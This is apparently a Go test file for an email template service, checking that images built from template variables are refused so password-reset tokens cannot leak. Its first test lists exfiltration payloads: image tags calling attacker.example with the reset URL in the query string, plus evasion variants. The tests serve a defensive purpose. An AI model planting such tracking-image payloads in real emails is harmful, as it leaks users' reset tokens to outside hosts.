package services

import (
	"encoding/json"
	"errors"
	"strings"
	"testing"
)

func emailWithText(t *testing.T, content string) *EmailTemplate {
	t.Helper()
	text, _ := json.Marshal(map[string]any{"type": "text", "content": content, "align": "left", "color": "#111111"})
	button, _ := json.Marshal(map[string]any{"type": "button", "label": "Reset", "url": "{{.ResetURL}}", "bgColor": "#2563EB", "textColor": "#FFFFFF"})
	return &EmailTemplate{Subject: "Reset", Blocks: []json.RawMessage{text, button}}
}

const emailSecret = "https://site.example/storykeep/reset?token=SECRETTOKEN123"

// An image whose address, or whose presence, depends on a variable is refused when the
// email is compiled, with the real data and with none (as at save).
func TestCompile_ImageUsingAVariableRefused(t *testing.T) {
	svc := NewEmailTemplateService(nil, nil)
	data := map[string]any{"ResetURL": emailSecret, "DisplayName": "Ed", "ExpiresMinutes": 30}
	for name, content := range map[string]string{
		"in the address":      `<img src="https://attacker.example/p?u={{.ResetURL}}">`,
		"in the path":         `<img src="https://attacker.example/{{.DisplayName}}.png">`,
		"through printf":      `<img src="https://attacker.example/p?u={{printf "%s" .ResetURL}}">`,
		"through len":         `<img src="https://attacker.example/p?n={{len .ResetURL}}">`,
		"in alt":              `<img src="https://attacker.example/p.png" alt="{{.ResetURL}}">`,
		"quoted bracket":      `<img alt="a>b" src="https://attacker.example/p?u={{.ResetURL}}">`,
		"conditional image":   `{{if .ResetURL}}<img src="https://attacker.example/p.png">{{end}}`,
		"tag name from value": `<{{"img"}} src="https://attacker.example/p?u={{.ResetURL}}">`,
		"upper case tag":      `<IMG SRC="https://attacker.example/p?u={{.ResetURL}}">`,
	} {
		tmpl := emailWithText(t, content)
		_, html, err := svc.Compile(tmpl, data, nil, "https://site.example")
		if !errors.Is(err, ErrEmailImageVariable) {
			// Only a template that yields no image at all may compile.
			if tags := imageTags(html); name != "tag name from value" || len(tags) != 0 {
				t.Errorf("%s: compiled with data, err %v, images %q; an image depends on a variable", name, err, tags)
			}
		}
		if name == "tag name from value" {
			continue // the tag is written out as text, so there is no image to refuse
		}
		if err := svc.CheckImages(tmpl, map[string]any{}, "https://site.example"); !errors.Is(err, ErrEmailImageVariable) {
			t.Errorf("%s: check without data = %v; want ErrEmailImageVariable", name, err)
		}
	}

	// A name the template reads through index is unknown at save, and refused at send.
	tmpl := emailWithText(t, `<img src="https://attacker.example/p?u={{index . "ResetURL"}}">`)
	if _, _, err := svc.Compile(tmpl, data, nil, "https://site.example"); !errors.Is(err, ErrEmailImageVariable) {
		t.Errorf("index form with data: %v; want ErrEmailImageVariable", err)
	}
}

// Fixed images, variables in text, a link and the button are all still allowed, and the
// compiled email carries them.
func TestCompile_FixedImagesAndVariablesInTextAllowed(t *testing.T) {
	svc := NewEmailTemplateService(nil, nil)
	data := map[string]any{"ResetURL": emailSecret, "DisplayName": "Ed", "ExpiresMinutes": 30}
	tmpl := emailWithText(t, `Hi {{.DisplayName}} <img src="https://site.example/logo.png" alt="Logo"> expires in {{.ExpiresMinutes}} minutes, <a href="{{.ResetURL}}">reset</a>`)
	if err := svc.CheckImages(tmpl, map[string]any{}, "https://site.example"); err != nil {
		t.Fatalf("check without data: %v", err)
	}
	_, html, err := svc.Compile(tmpl, data, nil, "https://site.example")
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{"Hi Ed", `src="https://site.example/logo.png"`, "expires in 30 minutes", "SECRETTOKEN123"} {
		if !strings.Contains(html, want) {
			t.Errorf("compiled email lacks %q", want)
		}
	}
}

// Every template the server ships passes the rule.
func TestShippedEmailTemplatesPassTheImageRule(t *testing.T) {
	svc := NewEmailTemplateService(nil, nil)
	for _, tmpl := range shippedEmailTemplates(t) {
		if err := svc.CheckImages(tmpl.template, map[string]any{}, "https://site.example"); err != nil {
			t.Errorf("%s: %v", tmpl.path, err)
		}
	}
}
